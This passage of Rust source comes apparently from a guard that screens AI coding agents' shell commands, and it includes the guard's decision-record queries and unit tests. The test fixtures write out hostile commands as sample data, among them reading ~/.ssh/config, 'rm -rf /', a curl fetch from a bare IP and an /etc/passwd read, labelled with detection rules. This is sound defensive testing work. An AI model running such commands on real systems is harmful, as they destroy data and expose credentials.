        for row in rows {
            let entry = facts
                .entry(row.session.to_string())
                .or_insert_with(|| (SessionFacts::default(), row.key.clone()));
            let (session, newest) = entry;
            session.decisions += 1;
            if row.flagged && row.outcome != "checked_only" {
                session.flagged += 1;
            }
            if let Some(ms) = recorded_at_ms(row.node) {
                session.first_at_ms = Some(session.first_at_ms.map_or(ms, |first| first.min(ms)));
                session.last_at_ms = Some(session.last_at_ms.map_or(ms, |last| last.max(ms)));
            }
            if session.decisions == 1 || row.key >= *newest {
                *newest = row.key.clone();
                session.channel = channel_of(row.node);
                if let Some(agent) = attr(row.node, "agent").filter(|agent| valid_agent(agent)) {
                    session.agent = Some(agent.to_string());
                }
                if let Some(project) =
                    attr(row.node, "project").filter(|project| valid_project(project))
                {
                    session.project = Some(project.to_string());
                }
            }
        }
        facts
            .into_iter()
            .map(|(session, (facts, _))| (session, facts))
            .collect()
    }

    /// The newest decision each agent is NAMED on, by agent id. A decision
    /// that names no agent (every record older than the field, and every hook
    /// line that does not say) counts for none: this is "last screened" for an
    /// agent the record identifies, never a guess.
    pub fn agents_last_seen(&self) -> BTreeMap<String, u64> {
        let mut seen: BTreeMap<String, u64> = BTreeMap::new();
        // A demo call names the agent whose hook it went through, but the
        // agent did not send it: it is no sign the agent is being screened.
        for node in self
            .nodes
            .iter()
            .filter(|node| node.kind == "command" && !is_demo(node))
        {
            let (Some(agent), Some(ms)) = (
                attr(node, "agent").filter(|agent| valid_agent(agent)),
                recorded_at_ms(node),
            ) else {
                continue;
            };
            let newest = seen.entry(agent.to_string()).or_insert(ms);
            *newest = (*newest).max(ms);
        }
        seen
    }

    /// When the newest decision of any kind was recorded, or `None` when no
    /// decision says. The count of decisions only ever grows, so it cannot say
    /// whether anything is reaching the guard NOW; this can.
    pub fn newest_decision_ms(&self) -> Option<u64> {
        self.nodes
            .iter()
            .filter(|node| node.kind == "command")
            .filter_map(recorded_at_ms)
            .max()
    }

    /// What the record says about an agent's commands reaching the guard.
    ///
    /// `innerwarden status` read the whole record as that proof: "N screening
    /// decision(s) recorded ... so commands really are reaching the guard". But
    /// a check run by hand is recorded too, and so is every drill and verify run
    /// (they screen through `innerwarden check`), so an install whose agent hook
    /// had never fired reported itself working on the strength of the operator's
    /// own checks (rc1-F20). Only a decision an agent's hook or the MCP proxy
    /// recorded is that evidence; checks are counted apart so the status can
    /// say why the count is zero.
    ///
    /// A node is a check when its channel says so or its mode does: a hook never
    /// records the `check` mode, and either one alone is enough to keep the node
    /// out of the agent count.
    pub fn screening_evidence(&self) -> ScreeningEvidence {
        let mut evidence = ScreeningEvidence::default();
        for node in self.nodes.iter().filter(|node| node.kind == "command") {
            let channel = channel_of(node);
            if channel == "check" || attr(node, "mode_at_decision") == Some("check") {
                evidence.by_hand += 1;
                continue;
            }
            if channel != "hook" && channel != "mcp" {
                continue;
            }
            // A demo call reached the hook, but the agent did not send it: an
            // install whose agent never ran a command said "commands really
            // are reaching the guard" after one `innerwarden demo`.
            if is_demo(node) {
                evidence.from_demo += 1;
                continue;
            }
            evidence.through_agents += 1;
            if let Some(ms) = recorded_at_ms(node) {
                evidence.newest_through_agents_ms = Some(
                    evidence
                        .newest_through_agents_ms
                        .map_or(ms, |newest| newest.max(ms)),
                );
            }
        }
        evidence
    }

    /// The newest decision each CHANNEL screened (`hook`, `mcp`), whether or
    /// not it named its agent: proof a screening path is working, for a hook
    /// written before hooks named their agent.
    pub fn channels_last_seen(&self) -> BTreeMap<&'static str, u64> {
        self.channel_times(false)
    }

    /// The newest decision each channel screened that names NO agent. A
    /// channel absent here holds only named decisions, so an agent none of
    /// them names has screened nothing through it.
    pub fn unnamed_channels_last_seen(&self) -> BTreeMap<&'static str, u64> {
        self.channel_times(true)
    }

    fn channel_times(&self, unnamed_only: bool) -> BTreeMap<&'static str, u64> {
        let mut seen: BTreeMap<&'static str, u64> = BTreeMap::new();
        for node in self
            .nodes
            .iter()
            .filter(|node| node.kind == "command" && !is_demo(node))
        {
            if unnamed_only && attr(node, "agent").is_some_and(valid_agent) {
                continue;
            }
            let channel = channel_of(node);
            if channel != "hook" && channel != "mcp" {
                continue;
            }
            let Some(ms) = recorded_at_ms(node) else {
                continue;
            };
            let newest = seen.entry(channel).or_insert(ms);
            *newest = (*newest).max(ms);
        }
        seen
    }

    /// One entry per flagged decision an agent made: what happened to it and
    /// the rules behind it, for the caller to count by what it reached for.
    /// Cheap: no linked labels, no sentence.
    pub fn flagged_summaries(&self) -> Vec<FlaggedSummary> {
        self.nodes
            .iter()
            .filter(|node| node.kind == "command" && is_flagged_agent_action(node))
            .map(|node| FlaggedSummary {
                outcome_key: outcome_key(node),
                rules: rules_of(node),
                reason_words: reason_words(node),
            })
            .collect()
    }

    /// How far back the record goes and how much of it the guard flagged.
    pub fn record_span(&self) -> RecordSpan {
        let mut span = RecordSpan::default();
        for node in self.nodes.iter().filter(|node| node.kind == "command") {
            span.decisions += 1;
            if is_flagged_agent_action(node) {
                span.flagged += 1;
            }
            if outcome_key(node) == "checked_only" {
                span.checked += 1;
            }
            if let Some(ms) = recorded_at_ms(node) {
                span.oldest_at_ms = Some(span.oldest_at_ms.map_or(ms, |oldest| oldest.min(ms)));
                span.newest_at_ms = Some(span.newest_at_ms.map_or(ms, |newest| newest.max(ms)));
            }
        }
        // Every node counts toward the cap, not only commands: `prune` drops
        // the oldest of all of them once the store holds this many.
        span.capped = self.nodes.len() >= Graph::MAX_NODES;
        span
    }

    /// The sessions with decisions in the record, newest last decision first
    /// (a session with no recorded time last), at most `limit` of them.
    ///
    /// Built from the decisions themselves, the same derivation as the
    /// `sessions` of a page, so a session anchor that outlived its commands is
    /// never listed, and neither is `session:host`, the container of host
    /// observations that holds no agent session.
    pub fn recent_sessions(&self, limit: usize) -> Vec<SessionSummary> {
        let rows = self.command_rows();
        let mut by_outcome: HashMap<&str, BTreeMap<&'static str, usize>> = HashMap::new();
        for row in &rows {
            *by_outcome
                .entry(row.session)
                .or_default()
                .entry(row.outcome)
                .or_insert(0) += 1;
        }
        let mut sessions: Vec<SessionSummary> = self
            .session_facts(&rows)
            .into_iter()
            .filter(|(id, _)| !id.is_empty() && id != "host")
            .map(|(id, facts)| SessionSummary {
                by_outcome: by_outcome.remove(id.as_str()).unwrap_or_default(),
                id,
                facts,
            })
            .collect();
        sessions.sort_by(|a, b| {
            b.facts
                .last_at_ms
                .cmp(&a.facts.last_at_ms)
                .then_with(|| a.id.cmp(&b.id))
        });
        sessions.truncate(limit);
        sessions
    }

    /// The agent's commands recorded at or after `from_ms`, split by outcome.
    ///
    /// A check by hand is not something an agent did, so it is left out. A
    /// node with no recorded time cannot be placed in a window: it is in the
    /// record's count and in no tally. The parts add up to `count` by
    /// construction, one key per node.
    pub fn agent_actions_tally(&self, from_ms: u64) -> Tally {
        let mut tally = Tally {
            all_monitor: true,
            ..Tally::default()
        };
        let mut latest: Option<(&Node, OrderKey)> = None;
        for node in self.nodes.iter().filter(|node| node.kind == "command") {
            if attr(node, "mode_at_decision") == Some("check") {
                continue;
            }
            let Some(ms) = recorded_at_ms(node) else {
                continue;
            };
            if ms < from_ms {
                continue;
            }
            tally.count += 1;
            let key = match outcome_key(node) {
                "checked_only" => "unplaced",
                other => other,
            };
            *tally.parts.entry(key).or_insert(0) += 1;
            if attr(node, "mode_at_decision") != Some("monitor") {
                tally.all_monitor = false;
            }
            if is_flagged(node) {
                tally.flagged += 1;
                let order = order_key(node);
                if latest.as_ref().is_none_or(|(_, newest)| order > *newest) {
                    latest = Some((node, order));
                }
            }
        }
        if tally.count == 0 {
            tally.all_monitor = false;
        }
        let out = self.linked_edges();
        tally.latest_flagged = latest.map(|(node, _)| self.decision_record(node, &out));
        tally
    }

    /// One page of decisions, newest first. See [`DecisionQuery`] and
    /// [`DecisionsPage`] for what each count covers.
    pub fn decisions_page(&self, query: &DecisionQuery) -> DecisionsPage {
        let rows = self.command_rows();
        let text = query
            .text
            .as_deref()
            .map(str::trim)
            .filter(|text| !text.is_empty())
            .map(str::to_lowercase);
        let verdict = query.verdict.as_deref();
        // A check by hand is flagged only when the reader asks for checks: it
        // is not something the agent did, and the counts beside the list (the
        // Overview's agent card among them) are about the agent.
        let wants_checks = query.outcome.as_deref() == Some("checked_only");
        // Every filter except the outcome and the reason, which each have a
        // count that sets its own filter aside.
        let base = |row: &Row<'_>| {
            (!query.flagged_only
                || (row.flagged && (wants_checks || row.outcome != "checked_only")))
                && verdict.is_none_or(|verdict| {
                    attr(row.node, "recommendation").unwrap_or("unknown") == verdict
                })
                && query
                    .session
                    .as_deref()
                    .is_none_or(|session| session_matches(session, row.session))
                && text
                    .as_deref()
                    .is_none_or(|text| row.node.label.to_lowercase().contains(text))
        };
        let outcome_ok = |row: &Row<'_>| query.outcome.as_deref().is_none_or(|o| row.outcome == o);
        let reason_ok = |row: &Row<'_>| {
            query.reason.as_deref().is_none_or(|r| row.reason == r)
                && query.reason_not.as_deref().is_none_or(|r| row.reason != r)
        };

        let mut by_outcome: BTreeMap<&'static str, usize> = BTreeMap::new();
        let mut reasons: HashMap<&str, (usize, &OrderKey, &Node)> = HashMap::new();
        let mut reason_outcomes: HashMap<&str, BTreeMap<&'static str, usize>> = HashMap::new();
        let mut matching: Vec<&Row<'_>> = Vec::new();
        let mut flagged_total = 0usize;
        for row in &rows {
            if row.flagged && row.outcome != "checked_only" {
                flagged_total += 1;
            }
            if !base(row) {
                continue;
            }
            if reason_ok(row) {
                *by_outcome.entry(row.outcome).or_insert(0) += 1;
            }
            if row.flagged && outcome_ok(row) {
                let entry = reasons
                    .entry(row.reason.as_str())
                    .or_insert((0, &row.key, row.node));
                entry.0 += 1;
                if row.key > *entry.1 {
                    entry.1 = &row.key;
                    entry.2 = row.node;
                }
                *reason_outcomes
                    .entry(row.reason.as_str())
                    .or_default()
                    .entry(row.outcome)
                    .or_insert(0) += 1;
            }
            if outcome_ok(row) && reason_ok(row) {
                matching.push(row);
            }
        }
        let total = matching.len();
        matching.sort_by(|a, b| b.key.cmp(&a.key));
        let after = query.cursor.as_ref().map(DecisionCursor::key);
        let limit = query.limit.clamp(1, MAX_DECISIONS_PAGE);
        let mut page: Vec<&Row<'_>> = matching
            .into_iter()
            .filter(|row| after.as_ref().is_none_or(|cursor| row.key < *cursor))
            .take(limit + 1)
            .collect();
        let more = page.len() > limit;
        page.truncate(limit);
        let next_cursor = if more {
            page.last().map(|row| {
                DecisionCursor {
                    ms: row.key.ms,
                    id: row.node.id.clone(),
                }
                .encode()
            })
        } else {
            None
        };

        let mut reason_list: Vec<ReasonCount> = reasons
            .into_iter()
            .map(|(key, (count, _, node))| ReasonCount {
                key: key.to_string(),
                words: reason_words(node),
                rules: rules_of(node),
                count,
                by_outcome: reason_outcomes.remove(key).unwrap_or_default(),
                explanation: explanation_of(node)
                    .chars()
                    .take(MAX_REASON_EXPLANATION_CHARS)
                    .collect(),
            })
            .collect();
        reason_list.sort_by(|a, b| b.count.cmp(&a.count).then_with(|| a.key.cmp(&b.key)));
        let reasons_distinct = reason_list.len();
        reason_list.truncate(REASONS_SHOWN);

        let out = self.linked_edges();
        let facts = self.session_facts(&rows);
        let items: Vec<DecisionRecord> = page
            .iter()
            .map(|row| self.decision_record(row.node, &out))
            .collect();
        let sessions = items
            .iter()
            .filter_map(|item| {
                facts
                    .get(item.session.as_str())
                    .map(|facts| (item.session.clone(), facts.clone()))
            })
            .collect();

        DecisionsPage {
            items,
            next_cursor,
            total,
            flagged_total,
            by_outcome,
            reasons: reason_list,
            reasons_distinct,
            record: self.record_span(),
            sessions,
        }
    }

    /// One decision by id, with its neighbours in its session, or `None` when
    /// the record no longer holds it (a prune dropped it) or never did.
    pub fn decision(&self, id: &str) -> Option<DecisionDetail> {
        let node = self
            .nodes
            .iter()
            .find(|node| node.kind == "command" && node.id == id)?;
        let rows = self.command_rows();
        let session = command_session(id).unwrap_or_default();
        let mut siblings: Vec<&Row<'_>> =
            rows.iter().filter(|row| row.session == session).collect();
        siblings.sort_by_key(|row| (seq_of(row.node), row.node.id.clone()));
        let at = siblings.iter().position(|row| row.node.id == id)?;
        let brief = |row: &&Row<'_>| DecisionBrief {
            id: row.node.id.clone(),
            command: row.node.label.clone(),
            outcome_key: row.outcome,
            recorded_at_ms: recorded_at_ms(row.node),
            flagged: row.flagged,
        };
        let before = siblings[at.saturating_sub(2)..at]
            .iter()
            .map(brief)
            .collect();
        let after = siblings.iter().skip(at + 1).take(1).map(brief).collect();
        let out = self.linked_edges();
        let facts = self.session_facts(&rows);
        Some(DecisionDetail {
            item: self.decision_record(node, &out),
            before,
            after,
            session: facts.get(session).cloned().unwrap_or_default(),
        })
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn identity_labels_are_kept_only_in_their_own_shape() {
        use super::DecisionOrigin;
        let good = DecisionOrigin {
            instance_id: Some("7f3a9c1e42b84d0e9a6c5f1b2d3e4a59".into()),
            trust: Some("confined".into()),
            ..DecisionOrigin::default()
        };
        assert_eq!(
            good.instance_label(),
            Some("7f3a9c1e42b84d0e9a6c5f1b2d3e4a59")
        );
        assert_eq!(good.trust_label(), Some("confined"));
        // The launcher's shape only: 32 lowercase hex. FAILS ON REVERT of the
        // strict check: the dashed, short and non-hex ids are kept.
        for bad in [
            "",
            "A",
            "a/b",
            "a b",
            &"a".repeat(65),
            "7f3a9c1e-42",
            &"a".repeat(31),
            &"z".repeat(32),
            "7f3a9c1e-2b84d0e9a6c5f1b2d3e4a59",
        ] {
            let o = DecisionOrigin {
                instance_id: Some(bad.into()),
                ..DecisionOrigin::default()
            };
            assert_eq!(o.instance_label(), None, "{bad:?}");
        }
        for bad in ["", "root", "Confined", "host_verified", "authenticated"] {
            let o = DecisionOrigin {
                trust: Some(bad.into()),
                ..DecisionOrigin::default()
            };
            assert_eq!(o.trust_label(), None, "{bad:?}");
        }
    }

    /// A deciding layer is one of four words; anything else is dropped, and
    /// with none the attribute is not written at all.
    #[test]
    fn a_deciding_layer_is_written_only_as_a_known_word() {
        use super::DecisionOrigin;
        use std::collections::BTreeMap;
        for word in ["hard", "general", "agent_type", "instance"] {
            let mut attrs = BTreeMap::new();
            DecisionOrigin {
                deciding_layer: Some(word.into()),
                ..DecisionOrigin::default()
            }
            .write_attrs(&mut attrs);
            assert_eq!(attrs.get("deciding_layer").map(String::as_str), Some(word));
        }
        for bad in ["", "Hard", "profile", "agent-type", "general "] {
            let mut attrs = BTreeMap::new();
            DecisionOrigin {
                deciding_layer: Some(bad.into()),
                ..DecisionOrigin::default()
            }
            .write_attrs(&mut attrs);
            assert!(!attrs.contains_key("deciding_layer"), "{bad:?}");
        }
        let mut attrs = BTreeMap::new();
        DecisionOrigin::default().write_attrs(&mut attrs);
        assert!(attrs.is_empty());
    }

    use super::*;
    use crate::{DecisionContext, DecisionMode, DecisionOutcome};
    use serde_json::{json, Value};

    fn verdict(recommendation: &str, explanation: &str) -> Value {
        json!({"recommendation": recommendation, "explanation": explanation})
    }

    fn context(mode: DecisionMode, outcome: DecisionOutcome, ms: u64) -> DecisionContext {
        DecisionContext {
            mode,
            outcome,
            recorded_at_ms: Some(ms),
        }
    }

    /// The mark of a decision a jail handed over is written as it came, a
    /// known word only; a word that is not one is dropped.
    #[test]
    fn reported_by_is_written_as_a_known_word_only() {
        let mut attrs = BTreeMap::new();
        DecisionOrigin {
            reported_by: Some("jail".into()),
            ..Default::default()
        }
        .write_attrs(&mut attrs);
        assert_eq!(attrs.get("reported_by").map(String::as_str), Some("jail"));
        let mut attrs = BTreeMap::new();
        DecisionOrigin {
            reported_by: Some("host".into()),
            ..Default::default()
        }
        .write_attrs(&mut attrs);
        assert!(!attrs.contains_key("reported_by"));
    }

    fn origin(rules: &[&str]) -> DecisionOrigin {
        DecisionOrigin {
            channel: Some(DecisionChannel::Hook),
            agent: Some("claude-code".into()),
            project: Some("my-app".into()),
            rules: rules.iter().map(|rule| rule.to_string()).collect(),
            ..DecisionOrigin::default()
        }
    }

    type FixtureRow = (
        &'static str,
        usize,
        &'static str,
        &'static str,
        &'static str,
        DecisionMode,
        DecisionOutcome,
        &'static [&'static str],
    );

    /// A small record: six decisions in one session and one in another,
    /// every outcome represented once.
    fn record() -> Graph {
        let mut g = Graph::new();
        let rows: [FixtureRow; 7] = [
            (
                "s1",
                0,
                "ls ~/.ssh",
                "allow",
                "no rule matched",
                DecisionMode::Monitor,
                DecisionOutcome::Allowed,
                &[],
            ),
            (
                "s1",
                1,
                "cat ~/.ssh/config",
                "deny",
                "reads sensitive credential path: `.ssh/`",
                DecisionMode::Monitor,
                DecisionOutcome::WouldBlock,
                &["sensitive_credential_read"],
            ),
            (
                "s1",
                2,
                "bash /tmp/run.sh",
                "review",
                "references world-writable directory: /tmp/",
                DecisionMode::Monitor,
                DecisionOutcome::Allowed,
                &["tmp_execution"],
            ),
            (
                "s1",
                3,
                "bash /tmp/other.sh",
                "review",
                "references world-writable directory: /tmp/",
                DecisionMode::Monitor,
                DecisionOutcome::Allowed,
                &["tmp_execution"],
            ),
            (
                "s1",
                4,
                "rm -rf /",
                "deny",
                "recursive removal of a root / system directory; dangerous command: rm",
                DecisionMode::Enforce,
                DecisionOutcome::Blocked,
                &["destructive_command", "dangerous_command"],
            ),
            (
                "s1",
                5,
                "curl http://203.0.113.9/x",
                "deny",
                "fetch from a bare IP",
                DecisionMode::Check,
                DecisionOutcome::Screened,
                &["bare_ip_fetch"],
            ),
            (
                "mcp:innerwarden",
                0,
                "MCP · fs · {\"path\":\"/etc/passwd\"}",
                "deny",
                "reads a sensitive file",
                DecisionMode::Monitor,
                DecisionOutcome::Allowed,
                &[],
            ),
        ];
        for (at, (session, seq, command, rec, why, mode, outcome, rules)) in rows.iter().enumerate()
        {
            g.ingest_verdict_with_origin(
                session,
                *seq,
                command,
                &verdict(rec, why),
                context(*mode, *outcome, 1_000 + at as u64 * 1_000),
                &DecisionOrigin {
                    channel: Some(if session.starts_with("mcp:") {
                        DecisionChannel::Mcp
                    } else {
                        DecisionChannel::Hook
                    }),
                    ..origin(rules)
                },
            );
        }
        g
    }

    /// The profile and the withheld relaxation are written only beside a
    /// deciding layer, the profile only in the shape of a name, and the
    /// withheld flag only when true.
    ///
    /// FAILS ON REVERT: write `profile` outside the `layer_label` branch and
    /// the origin with no layer carries it.
    #[test]
    fn the_profile_and_a_withheld_relaxation_ride_only_with_a_layer() {
        let mut with = BTreeMap::new();
        DecisionOrigin {
            deciding_layer: Some("general".into()),
            profile: Some("claude-code".into()),
            relaxation_withheld: true,
            ..DecisionOrigin::default()
        }
        .write_attrs(&mut with);
        assert_eq!(with["profile"], "claude-code");
        assert_eq!(with["relaxation_withheld"], "true");
        let mut without_layer = BTreeMap::new();
        DecisionOrigin {
            profile: Some("claude-code".into()),
            relaxation_withheld: true,
            ..DecisionOrigin::default()
        }
        .write_attrs(&mut without_layer);
        assert!(without_layer.is_empty(), "{without_layer:?}");
        let mut not_withheld = BTreeMap::new();
        DecisionOrigin {
            deciding_layer: Some("agent_type".into()),
            profile: Some("Bad Name".into()),
            ..DecisionOrigin::default()
        }
        .write_attrs(&mut not_withheld);
        assert!(!not_withheld.contains_key("profile"));
        assert!(!not_withheld.contains_key("relaxation_withheld"));
    }

    fn labelled(
        g: &mut Graph,
        session: &str,
        seq: usize,
        rec: &str,
        origin: &DecisionOrigin,
        ms: u64,
    ) {
        let outcome = if rec == "allow" {
            DecisionOutcome::Allowed
        } else {
            DecisionOutcome::Blocked
        };
        g.ingest_verdict_with_origin(
            session,
            seq,
            &format!("cmd {seq}"),
            &verdict(rec, "why"),
            context(DecisionMode::Enforce, outcome, ms),
            origin,
        );
    }

    /// A decision serves the labels its node holds, re-checked; a decision
    /// written with none serves no identity at all, and its JSON has no key.
    ///
    /// FAILS ON REVERT: make `identity_of` return `Some` unconditionally and
    /// the plain decision serialises an `identity` key.
    #[test]
    fn a_decision_serves_its_identity_labels_and_none_without_them() {
        let mut g = Graph::new();
        let id = "3f9a0c1e5b7d42a8c6e1f0b2d4a69c87";
        labelled(
            &mut g,
            "contain",
            0,
            "deny",
            &DecisionOrigin {
                instance_id: Some(id.into()),
                session_id: Some("a1b2c3d4-session".into()),
                trust: Some("confined".into()),
                trust_reason: Some("confined_by_namespace".into()),
                deciding_layer: Some("general".into()),
                profile: Some("claude-code".into()),
                relaxation_withheld: true,
                ..origin(&[])
            },
            10,
        );
        labelled(&mut g, "s2", 0, "deny", &origin(&[]), 20);
        let page = g.decisions_page(&DecisionQuery::default());
        let labelled = page
            .items
            .iter()
            .find(|item| item.session == "contain")
            .unwrap();
        assert_eq!(
            labelled.identity,
            Some(DecisionIdentity {
                instance_id: Some(id.into()),
                session_id: Some("a1b2c3d4-session".into()),
                trust: Some("confined".into()),
                trust_reason: Some("confined_by_namespace".into()),
                deciding_layer: Some("general".into()),
                profile: Some("claude-code".into()),
                relaxation_withheld: true,
                ..DecisionIdentity::default()
            })
        );
        let plain = page.items.iter().find(|item| item.session == "s2").unwrap();
        assert_eq!(plain.identity, None);
        let json = serde_json::to_value(plain).unwrap();
        assert!(json.get("identity").is_none(), "{json}");
        // A decision the host was not asked about serves no host key.
        let json = serde_json::to_value(labelled).unwrap();
        for key in ["trust_source", "host_decision", "host_withheld"] {
            assert!(json["identity"].get(key).is_none(), "{key}: {json}");
        }
    }

    /// What the host answered rides only beside a trust, each value in its
    /// shape, and is read back the same way.
    ///
    /// FAILS ON REVERT: write `trust_source` outside the trust branch and the
    /// origin with no trust carries it; drop a shape filter and its bad value
    /// is written.
    #[test]
    fn the_host_labels_ride_only_beside_a_trust_and_in_their_shape() {
        let host = DecisionOrigin {
            trust: Some("observed".into()),
            trust_reason: Some("host_decided".into()),
            trust_source: Some("host".into()),
            host_decision: Some("0f1e2d3c4b5a69788796a5b4c3d2e1f0".into()),
            host_withheld: Some("a_word_never_heard".into()),
            deciding_layer: Some("agent_type".into()),
            ..DecisionOrigin::default()
        };
        let mut attrs = BTreeMap::new();
        host.write_attrs(&mut attrs);
        assert_eq!(attrs["trust_source"], "host");
        assert_eq!(attrs["host_decision"], "0f1e2d3c4b5a69788796a5b4c3d2e1f0");
        assert_eq!(attrs["host_withheld"], "a_word_never_heard");
        assert_eq!(attrs["trust_reason"], "host_decided");

        let mut without_trust = BTreeMap::new();
        DecisionOrigin {
            trust: None,
            ..host.clone()
        }
        .write_attrs(&mut without_trust);
        for key in ["trust_source", "host_decision", "host_withheld"] {
            assert!(!without_trust.contains_key(key), "{key}");
        }

        let mut bad = BTreeMap::new();
        DecisionOrigin {
            trust_source: Some("kernel".into()),
            host_decision: Some("0F1E2D3C4B5A69788796A5B4C3D2E1F0".into()),
            host_withheld: Some("Kept, because".into()),
            ..host.clone()
        }
        .write_attrs(&mut bad);
        for key in ["trust_source", "host_decision", "host_withheld"] {
            assert!(!bad.contains_key(key), "{key}: {bad:?}");
        }

        let mut g = Graph::new();
        labelled(&mut g, "contain", 0, "allow", &host, 10);
        let page = g.decisions_page(&DecisionQuery {
            flagged_only: false,
            ..DecisionQuery::default()
        });
        let read = page.items[0].identity.clone().expect("identity");
        assert_eq!(read.trust_source.as_deref(), Some("host"));
        assert_eq!(
            read.host_decision.as_deref(),
            Some("0f1e2d3c4b5a69788796a5b4c3d2e1f0")
        );
        assert_eq!(read.host_withheld.as_deref(), Some("a_word_never_heard"));
    }

    /// Per instance: the newest trust label wins, sessions are newest first
    /// and capped, and a session's case is its newest flagged decision. A
    /// node with no instance id, or one of the wrong shape, adds nothing.
    ///
    /// FAILS ON REVERT: drop the `row.key > *key` check and the older label
    /// (observed) overwrites the newer one when it is read later.
    #[test]
    fn instance_activity_keeps_the_newest_label_and_the_sessions() {
        let mut g = Graph::new();
        let id = "3f9a0c1e5b7d42a8c6e1f0b2d4a69c87";
        let with = |session: &str, trust: &str, reason: &str| DecisionOrigin {
            instance_id: Some(id.into()),
            session_id: Some(session.into()),
            trust: Some(trust.into()),
            trust_reason: Some(reason.into()),
            ..origin(&[])
        };
        labelled(
            &mut g,
            "contain",
            2,
            "allow",
            &with("sess-b", "confined", "confined_by_namespace"),
            300,
        );
        labelled(
            &mut g,
            "contain",
            0,
            "deny",
            &with("sess-a", "observed", "launcher_not_trusted"),
            100,
        );
        labelled(
            &mut g,
            "contain",
            1,
            "allow",
            &with("sess-a", "observed", "launcher_not_trusted"),
            200,
        );
        labelled(&mut g, "s9", 0, "deny", &origin(&[]), 400);
        labelled(
            &mut g,
            "s8",
            0,
            "deny",
            &DecisionOrigin {
                instance_id: Some("Not/An/Id".into()),
                ..origin(&[])
            },
            500,
        );
        let activity = g.instance_activity(5);
        assert_eq!(activity.len(), 1, "{activity:?}");
        let one = &activity[id];
        assert_eq!(one.trust.as_deref(), Some("confined"));
        assert_eq!(one.trust_reason.as_deref(), Some("confined_by_namespace"));
        assert_eq!(one.last_at_ms, Some(300));
        assert_eq!(one.refused, 1);
        let ids: Vec<&str> = one.sessions.iter().map(|s| s.session_id.as_str()).collect();
        assert_eq!(ids, ["sess-b", "sess-a"]);
        assert_eq!(one.sessions[1].first_at_ms, Some(100));
        assert_eq!(one.sessions[1].last_at_ms, Some(200));
        assert_eq!(one.sessions[1].case_id.as_deref(), Some("cmd:contain:0"));
        assert_eq!(one.sessions[0].case_id, None);
        assert_eq!(g.instance_activity(1)[id].sessions.len(), 1);
    }

    #[test]
    fn origin_attrs_are_written_and_old_nodes_read_as_unknown() {
        let mut g = Graph::new();
        g.ingest_verdict_with_origin(
            "s1",
            0,
            "cat ~/.ssh/config",
            &verdict("deny", "reads sensitive credential path: `.ssh/`"),
            context(DecisionMode::Monitor, DecisionOutcome::WouldBlock, 5),
            &DecisionOrigin {
                channel: Some(DecisionChannel::Hook),
                agent: Some("claude-code".into()),
                project: Some("my-app".into()),
                rules: vec![
                    "sensitive_credential_read".into(),
                    "sensitive_credential_read".into(),
                ],
                ..DecisionOrigin::default()
            },
        );
        let node = g.nodes.iter().find(|n| n.kind == "command").unwrap();
        assert_eq!(attr(node, "channel"), Some("hook"));
        assert_eq!(attr(node, "agent"), Some("claude-code"));
        assert_eq!(attr(node, "project"), Some("my-app"));
        assert_eq!(attr(node, "rules"), Some("sensitive_credential_read"));

        // A node written by the older ingest path carries none of them, and
        // reads as unknown: no agent, no project, no rules.
        let mut old = Graph::new();
        old.ingest_verdict_with_context(
            "s1",
            0,
            "cat ~/.ssh/config",
            &verdict("deny", "reads sensitive credential path: `.ssh/`"),
            context(DecisionMode::Monitor, DecisionOutcome::WouldBlock, 5),
        );
        let node = old.nodes.iter().find(|n| n.kind == "command").unwrap();
        for key in ["channel", "agent", "project", "rules"] {
            assert!(!node.attrs.contains_key(key), "{key} must be absent");
        }
        let page = old.decisions_page(&DecisionQuery::default());
        assert_eq!(page.items[0].agent, None);
        assert_eq!(page.items[0].project, None);
        assert_eq!(
            page.items[0].channel, "hook",
            "a hook is this producer's default channel"
        );
        assert!(page.items[0].reason_key.starts_with("text:"));
    }

    #[test]
    fn origin_refuses_a_path_for_a_project_and_a_malformed_agent() {
        let mut attrs = BTreeMap::new();
        DecisionOrigin {
            channel: None,
            agent: Some("Claude Code".into()),
            project: Some("/Users/someone/my-app".into()),
            rules: vec!["ok_rule".into(), "not a rule".into()],
            ..DecisionOrigin::default()
        }
        .write_attrs(&mut attrs);
        assert!(!attrs.contains_key("agent"));
        assert!(!attrs.contains_key("project"), "a path is never a project");
        assert_eq!(attrs.get("rules").map(String::as_str), Some("ok_rule"));
    }

    #[test]
    fn flagged_page_lists_only_flagged_decisions_newest_first() {
        let g = record();
        let page = g.decisions_page(&DecisionQuery::default());
        let ids: Vec<&str> = page.items.iter().map(|item| item.id.as_str()).collect();
        // The check by hand (s1:5) is not the agent's: it is not listed.
        assert_eq!(
            ids,
            [
                "cmd:mcp:innerwarden:0",
                "cmd:s1:4",
                "cmd:s1:3",
                "cmd:s1:2",
                "cmd:s1:1"
            ]
        );
        assert!(page.items.iter().all(|item| item.flagged));
        assert_eq!(page.total, 5);
        assert_eq!(page.flagged_total, 5);
        assert_eq!(page.record.decisions, 7);
        assert_eq!(page.record.flagged, 5);
        assert_eq!(page.record.checked, 1);
        assert!(page.next_cursor.is_none());
        assert_eq!(page.items[0].channel, "mcp");
        assert_eq!(page.items[0].outcome_key, "unsafe_may_have_run");
        assert_eq!(page.items[1].outcome_key, "refused_before_run");
        assert_eq!(page.items[2].outcome_key, "flagged_ran");
        assert_eq!(page.items[4].outcome_key, "would_have_refused");
    }

    #[test]
    fn a_check_by_hand_is_listed_only_when_the_reader_asks_for_checks() {
        let g = record();
        let checks = g.decisions_page(&DecisionQuery {
            outcome: Some("checked_only".into()),
            ..DecisionQuery::default()
        });
        let ids: Vec<&str> = checks.items.iter().map(|item| item.id.as_str()).collect();
        assert_eq!(ids, ["cmd:s1:5"]);
        assert_eq!(checks.items[0].channel, "hook", "the origin said hook");
        // The whole-record count stays the agent's.
        assert_eq!(checks.flagged_total, 5);
        // The agent's card and the list count the same flagged decisions.
        assert_eq!(g.agent_actions_tally(0).flagged, checks.flagged_total);
        assert_eq!(g.decision("cmd:s1:5").unwrap().session.flagged, 4);
    }

    #[test]
    fn a_hidden_reason_leaves_the_list_and_the_bar_but_not_the_reasons() {
        let g = record();
        let hidden = g.decisions_page(&DecisionQuery {
            reason_not: Some("rule:tmp_execution".into()),
            ..DecisionQuery::default()
        });
        assert_eq!(hidden.total, 3);
        assert!(hidden
            .items
            .iter()
            .all(|item| item.reason_key != "rule:tmp_execution"));
        assert_eq!(hidden.by_outcome.values().sum::<usize>(), 3);
        assert!(
            hidden
                .reasons
                .iter()
                .any(|reason| reason.key == "rule:tmp_execution"),
            "the reasons list keeps the hidden one, so it can be shown again"
        );
        assert_eq!(hidden.flagged_total, 5);
    }

